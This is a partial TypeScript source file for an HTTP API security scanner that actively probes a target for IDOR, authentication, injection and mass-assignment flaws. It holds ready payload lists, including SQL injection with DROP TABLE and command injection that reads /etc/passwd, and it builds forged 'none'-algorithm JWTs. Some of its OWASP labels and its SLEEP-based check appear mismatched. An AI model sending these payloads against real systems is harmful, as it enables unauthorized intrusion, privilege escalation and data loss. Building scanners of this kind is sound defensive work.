/**
 * Production-Ready API Security Scanner
 * REAL HTTP-Based Security Testing Tool
 * 
 * Features:
 * - IDOR/BOLA (Broken Object Level Authorization) Testing
 * - Broken Authentication & JWT Security Testing  
 * - Injection Testing (SQLi, NoSQL, XSS, Command Injection)
 * - Mass Assignment Vulnerability Detection
 * - CORS Misconfiguration Testing
 * - SSL/TLS & Security Header Analysis
 * - Rate Limiting Detection
 * - Information Disclosure Detection
 * 
 * API Endpoints:
 * - POST /api/scan          - Full comprehensive security scan
 * - POST /api/test/idor     - IDOR vulnerability testing only
 * - POST /api/test/auth     - Authentication bypass testing only
 * - POST /api/test/injection - Injection vulnerability testing only
 * - GET  /health            - Health check endpoint
 */

import { createServer, IncomingMessage, ServerResponse } from 'node:http';

// ============================================================================
// Type Definitions
// ============================================================================

interface APIScanResult {
  vulnerabilityType: string;
  endpoint: string;
  method: string;
  severity: 'critical' | 'high' | 'medium' | 'low';
  evidence: {
    requestUrl: string;
    requestHeaders: Record<string, string>;
    requestBody?: string;
    responseStatus: number;
    responseBody: string;
    responseTime: number;
    [key: string]: unknown;
  };
  remediation: string;
  description?: string;
  owaspCategory?: string;
  cvssScore?: number;
}

interface ScanRequest {
  targetUrl: string;
  scanTypes?: Array<'idor' | 'auth' | 'injection' | 'mass-assignment' | 'cors' | 'headers' | 'rate-limit' | 'all'>;
  customHeaders?: Record<string, string>;
  authToken?: string;
  endpoints?: string[];
  maxRequests?: number;
  rateLimitDelay?: number;
}

interface ScanResponse {
  success: boolean;
  scanId?: string;
  results?: APIScanResult[];
  summary?: {
    totalFindings: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    riskScore: number;
    duration: number;
    requestsMade: number;
  };
  targetInfo?: TargetInfo;
  error?: string;
  timestamp: Date;
}

interface TargetInfo {
  url: string;
  statusCode: number;
  server?: string;
  technologies: string[];
  hasHttps: boolean;
  corsPolicy?: {
    allowOrigin?: string;
    allowCredentials?: string;
  };
  securityHeaders: Record<string, boolean>;
}

// ============================================================================
// Constants & Payloads
// ============================================================================

const IDOR_TEST_IDS = [
  // Sequential IDs
  '1', '2', '3', '4', '5', '10', '100', '999', '9999',
  // UUID patterns
  '00000000-0000-0000-0000-000000000001',
  '00000000-0000-0000-0000-000000000002',
  // Edge cases
  '0', '-1', '-999', '2147483647', '-2147483648',
  // Special values
  'null', 'undefined', 'true', 'false',
  // Admin/user escalation attempts
  'admin', 'administrator', 'root', 'superuser', 'system',
  'self', 'current', 'me', 'my', 'default',
  // Path traversal in ID
  '../1', '..%2f1', '%2e%2e/1', '..;/1'
];

const SQL_INJECTION_PAYLOADS = [
  "' OR '1'='1",
  '" OR "1"="1',
  "'; DROP TABLE users; --",
  "' UNION SELECT NULL--",
  "1' OR '1'='1' /*",
  "' UNION SELECT username,password FROM users--",
  "1; SELECT * FROM users",
  "' OR 1=1--",
  "') OR ('1'='1",
  "' OR ''='",
  "1' AND '1'='1",
  "admin'--",
  "' OR 1=1#",
  "1' ORDER BY 1--",
  "1' HAVING 1=1--"
];

const NOSQL_INJECTION_PAYLOADS = [
  '{"$gt": ""}',
  '{"$ne": null}',
  '{"$where": "true"}',
  '{"$gt": undefined}',
  '{"$regex": ".*"}',
  '{"$in": [true]}',
  '{"$exists": true}'
];

const XSS_PAYLOADS = [
  '<script>alert(1)</script>',
  '<img src=x onerror=alert(1)>',
  'javascript:alert(1)',
  '"<script>alert(1)</script>',
  '<svg onload=alert(1)>',
  "'-alert(1)-'",
  '<img/src=x onerror=alert(1)>',
  '<body onload=alert(1)>',
  '{{7*7}}',
  '${7*7}'
];

const COMMAND_INJECTION_PAYLOADS = [
  '; ls',
  '| ls',
  '$(ls)',
  '`ls`',
  '&& ls',
  '|| ls',
  '; cat /etc/passwd',
  '| cat /etc/passwd',
  '$(cat /etc/passwd)',
  '; whoami',
  '| whoami',
  '&& whoami'
];

// eslint-disable-next-line @typescript-eslint/no-explicit-any
const MASS_ASSIGNMENT_PAYLOADS: Record<string, any>[] = [
  // Privilege escalation
  {
    username: 'testuser',
    email: 'test@test.com',
    isAdmin: true,
    role: 'admin',
    verified: true,
    credits: 99999,
    permission_level: 999
  },
  // Role manipulation
  {
    email: 'attacker@evil.com',
    role_id: 1,
    is_admin: true,
    is_superuser: true,
    groups: ['admin']
  },
  // Financial manipulation
  {
    balance: 999999.99,
    account_type: 'premium',
    subscription: 'enterprise'
  },
  // Prototype pollution attempt
  {
    __proto__: { admin: true },
    ['constructor']: { prototype: { isAdmin: true } }
  }
];

const CORS_TEST_ORIGINS = [
  'https://evil.com',
  'https://attacker.com',
  'null',
  'https://malicious-site.com',
  'http://localhost:3000'
];

const COMMON_ENDPOINTS = [
  '/api/users',
  '/api/user',
  '/api/products',
  '/api/items',
  '/api/posts',
  '/api/orders',
  '/api/accounts',
  '/api/profiles',
  '/users',
  '/products',
  '/orders',
  '/accounts',
  '/v1/users',
  '/v1/orders',
  '/rest/users',
  '/rest/orders'
];

// ============================================================================
// HTTP Request Helper
// ============================================================================

async function makeHttpRequest(
  url: string,
  options: RequestInit & { timeout?: number } = {}
): Promise<{ response: Response; body: string; responseTimeMs: number }> {
  const timeout = options.timeout || 10000;
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), timeout);

  try {
    const startTime = Date.now();
    const response = await fetch(url, {
      ...options,
      signal: controller.signal
    });
    
    clearTimeout(timeoutId);
    const responseTimeMs = Date.now() - startTime;

    let body = '';
    try {
      body = await response.text();
    } catch {
      body = '';
    }

    return { response, body, responseTimeMs };
  } catch (error) {
    clearTimeout(timeoutId);
    throw error;
  }
}

function generateId(): string {
  return `scan_${Date.now()}_${Math.random().toString(36).substring(2, 11)}`;
}

function delay(ms: number): Promise<void> {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// ============================================================================
// IDOR/BOLA Testing Implementation
// ============================================================================

async function testIDOR(
  baseUrl: string,
  endpoint: string,
  authHeaders: Record<string, string>,
  maxRequests: number = 50
): Promise<APIScanResult[]> {
  const results: APIScanResult[] = [];
  const cleanBaseUrl = baseUrl.replace(/\/$/, '');
  let requestsMade = 0;

  console.log(`[IDOR Test] Testing endpoint: ${endpoint}`);

  for (const id of IDOR_TEST_IDS) {
    if (requestsMade >= maxRequests) break;

    const testUrl = `${cleanBaseUrl}${endpoint}/${encodeURIComponent(id)}`;
    
    try {
      const start = Date.now();
      const { response, body, responseTimeMs } = await makeHttpRequest(testUrl, {
        method: 'GET',
        headers: authHeaders,
        timeout: 5000
      });
      requestsMade++;
      const responseTime = Date.now() - start;

      // Check for successful access to potentially unauthorized resource
      if (response.status === 200 && body.length > 20) {
        // Heuristics to determine if actual data was returned
        const isLikelyData = 
          !body.toLowerCase().includes('not found') &&
          !body.toLowerCase().includes('unauthorized') &&
          !body.toLowerCase().includes('forbidden') &&
          !body.toLowerCase().includes('error') &&
          !body.toLowerCase().includes('invalid') &&
          body !== '{}' &&
          body !== 'null' &&
          body !== '[]';

        const looksLikeJson = body.trim().startsWith('{') || body.trim().startsWith('[');
        const hasDataFields = /"id"|"name"|"email"|"username"|"data"|"title"|"\w+Id"/.test(body);

        if (isLikelyData && (looksLikeJson || hasDataFields || body.length > 50)) {
          const severity: 'critical' | 'high' | 'medium' | 'low' = 
            ['admin', 'root', 'administrator'].includes(id.toLowerCase()) ? 'critical' :
            ['0', '-1', '-999'].includes(id) ? 'critical' : 'high';

          results.push({
            vulnerabilityType: 'idor',
            endpoint: `${endpoint}/${id}`,
            method: 'GET',
            severity,
            evidence: {
              requestUrl: testUrl,
              requestHeaders: authHeaders,
              responseStatus: response.status,
              responseBody: body.substring(0, 500),
              responseTime,
              testedId: id
            },
            description: `Resource accessible with manipulated ID "${id}". This indicates Broken Object Level Authorization (BOLA) allowing access to other users' resources.`,
            remediation: 'Implement proper authorization checks ensuring users can only access their own resources. Validate ownership at the business logic layer.',
            owaspCategory: 'API01:2023 - Broken Object Level Authorization',
            cvssScore: severity === 'critical' ? 8.6 : 7.5
          });
        }
      }
      
      // Small delay to avoid overwhelming the server
      await delay(50);
    } catch (error) {
      // Request failed, continue to next test
      console.log(`[IDOR Test] Request failed for ID ${id}: ${error instanceof Error ? error.message : 'Unknown error'}`);
    }
  }

  console.log(`[IDOR Test] Found ${results.length} potential IDOR vulnerabilities`);
  return results;
}

// ============================================================================
// Broken Authentication Testing Implementation
// ============================================================================

async function testBrokenAuth(
  baseUrl: string,
  endpoints: string[],
  authHeaders: Record<string, string>,
  maxRequests: number = 30
): Promise<APIScanResult[]> {
  const results: APIScanResult[] = [];
  const cleanBaseUrl = baseUrl.replace(/\/$/, '');
  let requestsMade = 0;

  const testEndpoints = endpoints.length > 0 ? endpoints : COMMON_ENDPOINTS.slice(0, 5);

  console.log(`[Auth Test] Testing ${testEndpoints.length} endpoints`);

  for (const endpoint of testEndpoints) {
    if (requestsMade >= maxRequests) break;

    const testUrl = `${cleanBaseUrl}${endpoint}`;

    // TEST 1: Access without authentication
    try {
      const noAuthHeaders = { ...authHeaders };
      delete noAuthHeaders['Authorization'];
      delete noAuthHeaders['authorization'];

      const start = Date.now();
      const { response, body, responseTimeMs } = await makeHttpRequest(testUrl, {
        method: 'GET',
        headers: {
          'User-Agent': 'APISecurityScanner/2.0',
          'Accept': 'application/json',
          ...noAuthHeaders
        },
        timeout: 5000
      });
      requestsMade++;
      const responseTime = Date.now() - start;

      if (response.status === 200 && body.length > 20) {
        results.push({
          vulnerabilityType: 'broken-authentication',
          endpoint,
          method: 'GET',
          severity: 'high',
          evidence: {
            requestUrl: testUrl,
            requestHeaders: { ...noAuthHeaders, Authorization: '[REMOVED]' },
            responseStatus: response.status,
            responseBody: body.substring(0, 300),
            responseTime,
            authTestType: 'no-auth-required'
          },
          description: `Endpoint accessible without authentication: ${endpoint}. Protected resources should require valid credentials.`,
          remediation: 'Implement proper authentication middleware for all protected endpoints. Use JWT/session validation on every request.',
          owaspCategory: 'API02:2023 - Broken Authentication',
          cvssScore: 7.5
        });
      }

      await delay(50);
    } catch (error) {
      console.log(`[Auth Test] No-auth test failed for ${endpoint}`);
    }

    if (requestsMade >= maxRequests) break;

    // TEST 2: JWT None Algorithm Attack
    try {
      // Create a fake JWT with "none" algorithm
      const header = btoa(JSON.stringify({ alg: 'none', typ: 'JWT' }));
      const payload = btoa(JSON.stringify({ 
        sub: 'admin', 
        role: 'admin', 
        isAdmin: true,
        iat: Math.floor(Date.now() / 1000),
        exp: Math.floor(Date.now() / 1000) + 3600
      }));
      const fakeToken = `${header}.${payload}.`;

      const start = Date.now();
      const { response, body, responseTimeMs } = await makeHttpRequest(testUrl, {
        method: 'GET',
        headers: {
          'User-Agent': 'APISecurityScanner/2.0',
          'Accept': 'application/json',
          'Authorization': `Bearer ${fakeToken}`
        },
        timeout: 5000
      });
      requestsMade++;
      const responseTime = Date.now() - start;

      if (response.status === 200 && body.length > 20) {
        results.push({
          vulnerabilityType: 'jwt-none-algorithm',
          endpoint,
          method: 'GET',
          severity: 'critical',
          evidence: {
            requestUrl: testUrl,
            requestHeaders: { Authorization: `Bearer ${fakeToken.substring(0, 50)}...` },
            responseStatus: response.status,
            responseBody: body.substring(0, 300),
            responseTime,
            fakeTokenType: 'none-algorithm'
          },
          description: 'Server accepts JWT tokens with "none" algorithm, allowing token forgery and privilege escalation.',
          remediation: 'Explicitly reject "none" algorithm in JWT validation. Use a whitelist of allowed algorithms (HS256, RS256).',
          owaspCategory: 'API02:2023 - Broken Authentication',
          cvssScore: 9.8
        });
      }

      await delay(50);
    } catch (error) {
      console.log(`[Auth Test] JWT none algorithm test failed for ${endpoint}`);
    }

    if (requestsMade >= maxRequests) break;

    // TEST 3: Algorithm Confusion Attack (RS256 -> HS256)
    try {
      // Create a fake token that tries to exploit algorithm confusion
      const header = btoa(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
      const payload = btoa(JSON.stringify({ 
        sub: 'admin', 
        role: 'admin', 
        isAdmin: true,
        iat: Math.floor(Date.now() / 1000)
      }));
      // Sign with a weak/common secret
      const signature = btoa('secret');
      const confusedToken = `${header}.${payload}.${signature}`;

      const start = Date.now();
      const { response, body, responseTimeMs } = await makeHttpRequest(testUrl, {
        method: 'GET',
        headers: {
          'User-Agent': 'APISecurityScanner/2.0',
          'Accept': 'application/json',
          'Authorization': `Bearer ${confusedToken}`
        },
        timeout: 5000
      });
      requestsMade++;
      const responseTime = Date.now() - start;

      if (response.status === 200 && body.length > 20) {
        results.push({
          vulnerabilityType: 'jwt-algorithm-confusion',
          endpoint,
          method: 'GET',
          severity: 'critical',
          evidence: {
            requestUrl: testUrl,
            requestHeaders: { Authorization: `Bearer ${confusedToken.substring(0, 50)}...` },
            responseStatus: response.status,
            responseBody: body.substring(0, 300),
            responseTime,
            attackType: 'algorithm-confusion-RS256-to-HS256'
          },
          description: 'Server may be vulnerable to JWT algorithm confusion attack. An attacker can forge tokens by changing the algorithm from RS256 to HS256.',
          remediation: 'Explicitly verify the expected algorithm for each JWT. Never use the algorithm specified in the token header without validation.',
          owaspCategory: 'API02:2023 - Broken Authentication',
          cvssScore: 9.8
        });
      }

      await delay(50);
    } catch (error) {
      console.log(`[Auth Test] Algorithm confusion test failed for ${endpoint}`);
    }
  }

  console.log(`[Auth Test] Found ${results.length} authentication issues`);
  return results;
}

// ============================================================================
// Injection Testing Implementation
// ============================================================================

async function testInjection(
  baseUrl: string,
  endpoints: string[],
  authHeaders: Record<string, string>,
  maxRequests: number = 80
): Promise<APIScanResult[]> {
  const results: APIScanResult[] = [];
  const cleanBaseUrl = baseUrl.replace(/\/$/, '');
  let requestsMade = 0;

  const testEndpoints = endpoints.length > 0 ? endpoints : COMMON_ENDPOINTS.slice(0, 3);

  console.log(`[Injection Test] Running SQLi, NoSQL, XSS, Command Injection tests on ${testEndpoints.length} endpoints`);

  for (const endpoint of testEndpoints) {
    if (requestsMade >= maxRequests) break;

    const baseEndpointUrl = `${cleanBaseUrl}${endpoint}`;

    // ================================================================
    // SQL Injection Tests
    // ================================================================
    console.log(`[Injection Test] Running SQL injection tests on ${endpoint}`);
    
    for (const payload of SQL_INJECTION_PAYLOADS.slice(0, 8)) {
      if (requestsMade >= maxRequests) break;

      // Test via query parameter
      const injectUrls = [
        `${baseEndpointUrl}?id=${encodeURIComponent(payload)}`,
        `${baseEndpointUrl}?search=${encodeURIComponent(payload)}`,
        `${baseEndpointUrl}?q=${encodeURIComponent(payload)}`,
        `${baseEndpointUrl}?filter=${encodeURIComponent(payload)}`
      ];

      for (const injectUrl of injectUrls) {
        if (requestsMade >= maxRequests) break;

        try {
          const start = Date.now();
          const { response, body, responseTimeMs } = await makeHttpRequest(injectUrl, {
            method: 'GET',
            headers: {
              'User-Agent': 'APISecurityScanner/2.0',
              'Accept': 'application/json, text/html',
              ...authHeaders
            },
            timeout: 8000 // Longer timeout for time-based detection
          });
          requestsMade++;
          const responseTime = Date.now() - start;

          // SQL Error patterns
          const sqlErrorPatterns = [
            /sql syntax/i,
            /mysql/i,
            /postgresql/i,
            /oracle/i,
            /sqlite/i,
            /unclosed quotation/i,
            /quoted string/i,
            /mysql_fetch/i,
            /ORA-/i,
            /PLS-/i,
            /SQLSTATE/,
            /syntax error.*sql/i,
            /unexpected token/i,
            /unrecognized token/i,
            /warning: mysql/i,
            /postgresql.*error/i,
            /microsoft.*odbc/i,
            /sqlite3.*error/i,
            /postgres.*error/i
          ];

          // Check for SQL errors in response
          for (const pattern of sqlErrorPatterns) {
            if (pattern.test(body)) {
              results.push({
                vulnerabilityType: 'sql-injection',
                endpoint,
                method: 'GET',
                severity: 'critical',
                evidence: {
                  requestUrl: injectUrl,
                  requestHeaders: authHeaders,
                  responseStatus: response.status,
                  responseBody: body.substring(0, 500),
                  responseTime,
                  payload: payload.substring(0, 100),
                  errorPattern: pattern.source
                },
                description: `SQL injection vulnerability detected. The application returns database errors indicating unsanitized input is being processed.`,
                remediation: 'Use parameterized queries or prepared statements. Implement input validation and output encoding. Use ORM with proper escaping.',
                owaspCategory: 'API08:2023 - Security Misconfiguration',
                cvssScore: 9.8
              });
              break;
            }
          }

          // Time-based SQLi detection (for SLEEP/BENCHMARK payloads)
          if ((payload.includes('SLEEP') || payload.includes('sleep') || payload.includes('BENCHMARK')) && responseTimeMs > 4000) {
            results.push({
              vulnerabilityType: 'time-based-sql-injection',
              endpoint,
              method: 'GET',
              severity: 'critical',
              evidence: {
                requestUrl: injectUrl,
                requestHeaders: authHeaders,
                responseStatus: response.status,
                responseBody: '(time-based detection)',
                responseTime,
                payload: payload.substring(0, 100)
              },
              description: `Possible time-based SQL injection detected. Response took ${responseTimeMs}ms (threshold: 4000ms), indicating the payload may have executed a SLEEP/delay command.`,
              remediation: 'Use parameterized queries. Implement query execution timeouts. Validate and sanitize all user input.',
              owaspCategory: 'API08:2023 - Security Misconfiguration',
              cvssScore: 8.5
            });
          }

          // Boolean-based detection (different responses)
          if (payload.includes("' OR '1'='1") && response.status === 200 && body.length > 100) {
            // Compare with normal request
            try {
              const { response: normalResp, body: normalBody } = await makeHttpRequest(
                `${baseEndpointUrl}?id=1`,
                { method: 'GET', headers: authHeaders, timeout: 5000 }
              );
              
              if (normalResp.status !== response.status || body.length !== normalBody.length) {
                // Different response might indicate injection worked
                if (!results.find(r => r.evidence.payload === payload)) {
                  results.push({
                    vulnerabilityType: 'boolean-sql-injection',
                    endpoint,
                    method: 'GET',
                    severity: 'high',
                    evidence: {
                      requestUrl: injectUrl,
                      requestHeaders: authHeaders,
                      responseStatus: response.status,
                      responseBody: body.substring(0, 400),
                      responseTime,
                      payload: payload.substring(0, 100),
                      normalResponseStatus: normalResp.status,
                      normalResponseBodyLength: normalBody.length
                    },
                    description: 'Possible boolean-based SQL injection. Application responds differently to malicious input compared to normal input.',
                    remediation: 'Use parameterized queries. Implement consistent error handling that does not reveal SQL state.',
                    owaspCategory: 'API08:2023 - Security Misconfiguration',
                    cvssScore: 7.5
                  });
                }
              }
            } catch {
              // Normal request failed, continue
            }
          }

          await delay(50);
        } catch (error) {
          // Request failed
        }
      }
    }

    // ================================================================
    // NoSQL Injection Tests
    // ================================================================
    console.log(`[Injection Test] Running NoSQL injection tests on ${endpoint}`);

    for (const payload of NOSQL_INJECTION_PAYLOADS) {
      if (requestsMade >= maxRequests) break;

      const injectUrl = `${baseEndpointUrl}?q=${encodeURIComponent(payload)}&search=${encodeURIComponent(payload)}`;

      try {
        const start = Date.now();
        const { response, body, responseTimeMs } = await makeHttpRequest(injectUrl, {
          method: 'GET',
          headers: {
            'User-Agent': 'APISecurityScanner/2.0',
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            ...authHeaders
          },
          timeout: 5000
        });
        requestsMade++;
        const responseTime = Date.now() - start;

        // NoSQL error indicators
        const nosqlPatterns = [
          /mongo/i,
          /mongodb/i,
          /bson/i,
          /\$where/i,
          /\$ne/i,
          /\$gt/i,
          /\$regex/i,
          /cast to object/i,
          /query not formatted/i,
          /syntax error.*json/i
        ];

        const isNosqlVulnerable = 
          nosqlPatterns.some(p => p.test(body)) ||
          (response.status === 200 && body.includes('"data":') && JSON.stringify(payload).length < 20);

        if (isNosqlVulnerable || (response.status === 500 && /mongo|bson/i.test(body))) {
          results.push({
            vulnerabilityType: 'nosql-injection',
            endpoint,
            method: 'GET',
            severity: 'high',
            evidence: {
              requestUrl: injectUrl,
              requestHeaders: authHeaders,
              responseStatus: response.status,
              responseBody: body.substring(0, 400),
              responseTime,
              payload: typeof payload === 'string' ? payload : JSON.stringify(payload)
            },
            description: 'NoSQL injection vulnerability detected. MongoDB operators are being processed without proper sanitization.',
            remediation: 'Use strict schema validation. Allowlist only required query operators. Sanitize all user input before passing to NoSQL queries.',
            owaspCategory: 'API08:2023 - Security Misconfiguration',
            cvssScore: 8.0
          });
        }

        await delay(50);
      } catch (error) {
        // Request failed
      }
    }

    // Also test NoSQL injection via POST body
    for (const payload of NOSQL_INJECTION_PAYLOADS.slice(0, 3)) {
      if (requestsMade >= maxRequests) break;

      try {
        const start = Date.now();
        const { response, body, responseTimeMs } = await makeHttpRequest(baseEndpointUrl, {
          method: 'POST',
          headers: {
            'User-Agent': 'APISecurityScanner/2.0',
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            ...authHeaders
          },
          body: JSON.stringify({ username: payload, search: payload }),
          timeout: 5000
        });
        requestsMade++;
        const responseTime = Date.now() - start;

        if (/mongo|bson|\$ne|\$gt/i.test(body) || response.status === 500) {
          results.push({
            vulnerabilityType: 'nosql-injection-post',
            endpoint,
            method: 'POST',
            severity: 'high',
            evidence: {
              requestUrl: baseEndpointUrl,
              requestHeaders: { ...authHeaders, 'Content-Type': 'application/json' },
              requestBody: JSON.stringify({ username: '[PAYLOAD]', search: '[PAYLOAD]' }),
              responseStatus: response.status,
              responseBody: body.substring(0, 400),
              responseTime,
              payload: JSON.stringify(payload)
            },
            description: 'NoSQL injection via POST body detected. Malicious operators in request body are processed by the database.',
            remediation: 'Validate and sanitize all input fields. Use schema validation libraries. Reject requests containing MongoDB operators.',
            owaspCategory: 'API08:2023 - Security Misconfiguration',
            cvssScore: 8.0
          });
        }

        await delay(50);
      } catch (error) {
        // Request failed
      }
    }

    // ================================================================
    // XSS (Cross-Site Scripting) Tests
    // ================================================================
    console.log(`[Injection Test] Running XSS tests on ${endpoint}`);

    for (const payload of XSS_PAYLOADS.slice(0, 6)) {
      if (requestsMade >= maxRequests) break;

      const xssUrls = [
        `${baseEndpointUrl}?q=${encodeURIComponent(payload)}`,
        `${baseEndpointUrl}?search=${encodeURIComponent(payload)}`,
        `${baseEndpointUrl}?name=${encodeURIComponent(payload)}`,
        `${baseEndpointUrl}?input=${encodeURIComponent(payload)}`
      ];

      for (const xssUrl of xssUrls) {
        if (requestsMade >= maxRequests) break;

        try {
          const start = Date.now();
          const { response, body, responseTimeMs } = await makeHttpRequest(xssUrl, {
            method: 'GET',
            headers: {
              'User-Agent': 'APISecurityScanner/2.0',
              'Accept': 'text/html,application/json,*/*',
              ...authHeaders
            },
            timeout: 5000
          });
          requestsMade++;
          const responseTime = Date.now() - start;

          // Check if payload is reflected unescaped in response
          const escapedPayload = payload.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
          
          // Direct reflection check
          const isReflected = new RegExp(escapedPayload, 'i').test(body);
          
          // Partial reflection checks for common XSS vectors
          const partialReflection = 
            body.includes('<script>') ||
            body.includes('onerror=') ||
            body.includes('onload=') ||
            body.includes('javascript:') ||
            body.includes('alert(');

          if (isReflected || partialReflection) {
            results.push({
              vulnerabilityType: 'xss-reflected',
              endpoint,
              method: 'GET',
              severity: 'high',
              evidence: {
                requestUrl: xssUrl,
                requestHeaders: authHeaders,
                responseStatus: response.status,
                responseBody: body.substring(0, 500),
                responseTime,
                payload: payload.substring(0, 100),
                reflectionType: isReflected ? 'full-reflection' : 'partial-reflection'
              },
              description: 'Cross-Site Scripting (XSS) vulnerability detected. User input is reflected in response without proper encoding/sanitization.',
              remediation: 'Encode all output before rendering. Implement Content-Security-Policy headers. Validate and sanitize all user input using established libraries.',
              owaspCategory: 'API08:2023 - Security Misconfiguration',
              cvssScore: 7.5
            });
            break; // One XSS finding per endpoint is sufficient
          }

          await delay(50);
        } catch (error) {
          // Request failed
        }
      }
    }

    // ================================================================
    // Command Injection Tests
    // ================================================================
    console.log(`[Injection Test] Running command injection tests on ${endpoint}`);

    for (const payload of COMMAND_INJECTION_PAYLOADS.slice(0, 5)) {
      if (requestsMade >= maxRequests) break;

      const cmdInjectUrl = `${baseEndpointUrl}?file=${encodeURIComponent(payload)}&path=${encodeURIComponent(payload)}&cmd=${encodeURIComponent(payload)}`;

      try {
        const start = Date.now();
        const { response, body, responseTimeMs } = await makeHttpRequest(cmdInjectUrl, {
          method: 'GET',
          headers: {
            'User-Agent': 'APISecurityScanner/2.0',
            'Accept': 'text/plain,application/json,*/*',
            ...authHeaders
          },
          timeout: 8000 // Longer timeout for command execution
        });
        requestsMade++;
        const responseTime = Date.now() - start;

        // Command injection indicators
        const cmdPatterns = [
          /root:.*:0:0/,           // /etc/passwd content
          /bin\/bash/,
          /bin\/sh/,
          /uid=\d+.*gid=\d+/,      // whoami/id output
          /total \d+/,             // ls output
          /drwxr-xr-x/,            // ls -la output
          /file.*\.txt/,           // cat file listing
          /Documents|Downloads|Desktop/  // home directory listing
        ];

        const isCommandInjected = cmdPatterns.some(p => p.test(body));

        // Time-based detection for commands like sleep
        const isTimeBased = responseTimeMs > 4000 && (payload.includes('sleep') || payload.includes('ping'));

        if (isCommandInjected || isTimeBased) {
          results.push({
            vulnerabilityType: 'command-injection',
            endpoint,
            method: 'GET',
            severity: 'critical',
            evidence: {
              requestUrl: cmdInjectUrl,
              requestHeaders: authHeaders,
              responseStatus: response.status,
              responseBody: body.substring(0, 500),
              responseTime,
              payload: payload.substring(0, 50),
              detectionType: isTimeBased ? 'time-based' : 'output-based'
            },
            description: 'Operating system command injection vulnerability detected. User input is passed to system shell without proper sanitization.',
            remediation: 'Never pass user input directly to shell commands. Use safe APIs/libraries instead of system calls. Implement allowlists for acceptable input.',
            owaspCategory: 'API08:2023 - Security Misconfiguration',
            cvssScore: 10.0
          });
          break;
        }

        await delay(50);
      } catch (error) {
        // Request failed
      }
    }
  }

  console.log(`[Injection Test] Found ${results.length} injection vulnerabilities`);
  return results;
}

// ============================================================================
// Mass Assignment Testing Implementation
// ============================================================================

async function testMassAssignment(
  baseUrl: string,
  endpoints: string[],
  authHeaders: Record<string, string>,
  maxRequests: number = 20
): Promise<APIScanResult[]> {
  const results: APIScanResult[] = [];
  const cleanBaseUrl = baseUrl.replace(/\/$/, '');
  let requestsMade = 0;

  const testEndpoints = endpoints.length > 0 ? endpoints : ['/api/users', '/api/profile', '/users', '/api/accounts'];

  console.log(`[Mass Assignment Test] Testing ${testEndpoints.length} endpoints`);

  for (const endpoint of testEndpoints) {
    if (requestsMade >= maxRequests) break;

    const testUrl = `${cleanBaseUrl}${endpoint}`;

    for (const payload of MASS_ASSIGNMENT_PAYLOADS) {
      if (requestsMade >= maxRequests) break;

      // Test with PUT method (update)
      try {
        const start = Date.now();
        const { response, body, responseTimeMs } = await makeHttpRequest(testUrl, {
          method: 'PUT',
          headers: {
            'User-Agent': 'APISecurityScanner/2.0',
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            ...authHeaders
          },
          body: JSON.stringify(payload),
          timeout: 5000
        });
        requestsMade++;
        const responseTime = Date.now() - start;

        // Check if mass assignment was successful
        if ([200, 201, 204].includes(response.status)) {
          const responseBody = body.toLowerCase();
          
          // Look for signs that privileged fields were accepted
          const acceptedPrivilegedFields = [];
          
          if (responseBody.includes('admin')) acceptedPrivilegedFields.push('role/admin');
          if (responseBody.includes('isadmin') || responseBody.includes('is_admin')) acceptedPrivilegedFields.push('isAdmin');
          if (responseBody.includes('verified')) acceptedPrivilegedFields.push('verified');
          if (responseBody.includes('credit') || responseBody.includes('balance')) acceptedPrivilegedFields.push('credits/balance');
          if (responseBody.includes('permission')) acceptedPrivilegedFields.push('permissions');
          if (responseBody.includes('superuser')) acceptedPrivilegedFields.push('superuser');
          if (responseBody.includes('99999') || responseBody.includes('999999')) acceptedPrivilegedFields.push('manipulated-values');

          if (acceptedPrivilegedFields.length > 0) {
            results.push({
              vulnerabilityType: 'mass-assignment',
              endpoint,
              method: 'PUT',
              severity: acceptedPrivilegedFields.includes('role/admin') || acceptedPrivilegedFields.includes('isAdmin') ? 'critical' : 'high',
              evidence: {
                requestUrl: testUrl,
                requestHeaders: { ...authHeaders, 'Content-Type': 'application/json' },
                requestBody: JSON.stringify(payload),
                responseStatus: response.status,
                responseBody: body.substring(0, 500),
                responseTime,
                acceptedFields: acceptedPrivilegedFields
              },
              description: `Mass assignment vulnerability detected. API accepts arbitrary object properties including privileged fields: ${acceptedPrivilegedFields.join(', ')}`,
              remediation: 'Use explicit allowlists for fields that can be set via API. Implement DTOs/schema validation. Reject unknown properties. Use libraries that support field filtering.',
              owaspCategory: 'API03:2023 - Excessive Data Exposure',
              cvssScore: acceptedPrivilegedFields.includes('role/admin') ? 8.5 : 7.0
            });
          }
        }

        await delay(50);
      } catch (error) {
        // PUT failed, try PATCH
      }

      if (requestsMade >= maxRequests) break;

      // Test with PATCH method (partial update)
      try {
        const start = Date.now();
        const { response, body, responseTimeMs } = await makeHttpRequest(testUrl, {
          method: 'PATCH',
          headers: {
            'User-Agent': 'APISecurityScanner/2.0',
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            ...authHeaders
          },
          body: JSON.stringify(payload),
          timeout: 5000
        });
        requestsMade++;
        const responseTime = Date.now() - start;

        if ([200, 201, 204].includes(response.status)) {
          const responseBody = body.toLowerCase();
          
          if (responseBody.includes('admin') || responseBody.includes('isadmin') || 
              responseBody.includes('verified') || responseBody.includes('credit')) {
            // Avoid duplicate findings
            if (!results.find(r => r.endpoint === endpoint && r.method === 'PATCH')) {
              results.push({
                vulnerabilityType: 'mass-assignment-patch',
                endpoint,
                method: 'PATCH',
                severity: 'high',
                evidence: {
                  requestUrl: testUrl,
                  requestHeaders: { ...authHeaders, 'Content-Type': 'application/json' },
                  requestBody: JSON.stringify(payload),
                  responseStatus: response.status,
                  responseBody: body.substring(0, 500),
                  responseTime
                },
                description: 'Mass assignment via PATCH detected. API accepts arbitrary properties in partial updates.',
                remediation: 'Implement field-level authorization for PATCH operations. Use explicit allowlists.',
                owaspCategory: 'API03:2023 - Excessive Data Exposure',
                cvssScore: 7.0
              });
            }
          }
        }

        await delay(50);
      } catch (error) {
        // PATCH failed
      }

      if (requestsMade >= maxRequests) break;

      // Test with POST method (create)
      try {
        const postUrl = testUrl.endsWith('/') ? testUrl.slice(0, -1) : testUrl;
        const start = Date.now();
